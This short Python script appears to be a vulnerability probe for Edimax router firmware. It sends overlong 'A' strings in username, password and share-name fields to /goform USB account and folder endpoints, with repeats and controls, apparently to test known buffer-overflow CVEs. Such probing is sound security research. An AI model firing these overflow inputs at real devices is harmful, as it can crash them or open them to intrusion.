import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-usb-probe2.json'
cases = []
# formUSBAccount UserName boundary
for n in (128, 160, 192, 224, 256, 320):
    cases.append({'name':f'formUSBAccount_addFolder_UserName_{n}','path':'/goform/formUSBAccount','body':f'addFolder=1&Share=ON&Required=ON&UserName={"A"*n}&Password=pw&USBReadWrite=1','markers':[]})
# Password boundary
for n in (64, 96, 128, 160, 256):
    cases.append({'name':f'formUSBAccount_addFolder_Password_{n}','path':'/goform/formUSBAccount','body':f'addFolder=1&Share=ON&Required=ON&UserName=user1&Password={"A"*n}&USBReadWrite=1','markers':[]})
# Repeats
for rep in (1,2,3):
    cases.append({'name':f'formUSBAccount_addFolder_UserName_256_repeat{rep}','path':'/goform/formUSBAccount','body':f'addFolder=1&Share=ON&Required=ON&UserName={"A"*256}&Password=pw&USBReadWrite=1','markers':[]})
for rep in (1,2,3):
    cases.append({'name':f'formUSBAccount_addFolder_Password_256_repeat{rep}','path':'/goform/formUSBAccount','body':f'addFolder=1&Share=ON&Required=ON&UserName=user1&Password={"A"*256}&USBReadWrite=1','markers':[]})
# Controls
cases.append({'name':'formUSBAccount_no_addFolder_UserName_256_control','path':'/goform/formUSBAccount','body':f'Share=ON&Required=ON&UserName={"A"*256}&Password=pw&USBReadWrite=1','markers':[]})
cases.append({'name':'formUSBAccount_no_addFolder_Password_256_control','path':'/goform/formUSBAccount','body':f'Share=ON&Required=ON&UserName=user1&Password={"A"*256}&USBReadWrite=1','markers':[]})
# formUSBFolder longer ShareName / SelectName
for n in (256, 384, 512, 1024, 2048):
    cases.append({'name':f'formUSBFolder_addFolder_ShareName_{n}','path':'/goform/formUSBFolder','body':f'addFolder=1&AllF=ON&ShareName={"A"*n}&SelectName=share&configNum=0','markers':[]})
for n in (128, 256, 512, 1024):
    cases.append({'name':f'formUSBFolder_addFolder_SelectName_{n}','path':'/goform/formUSBFolder','body':f'addFolder=1&AllF=ON&ShareName=share1&SelectName={"A"*n}&configNum=0','markers':[]})
cases.append({'name':'formUSBFolder_no_addFolder_ShareName_512_control','path':'/goform/formUSBFolder','body':f'AllF=ON&ShareName={"A"*512}&SelectName=share&configNum=0','markers':[]})
p.CASES = cases
p.main()
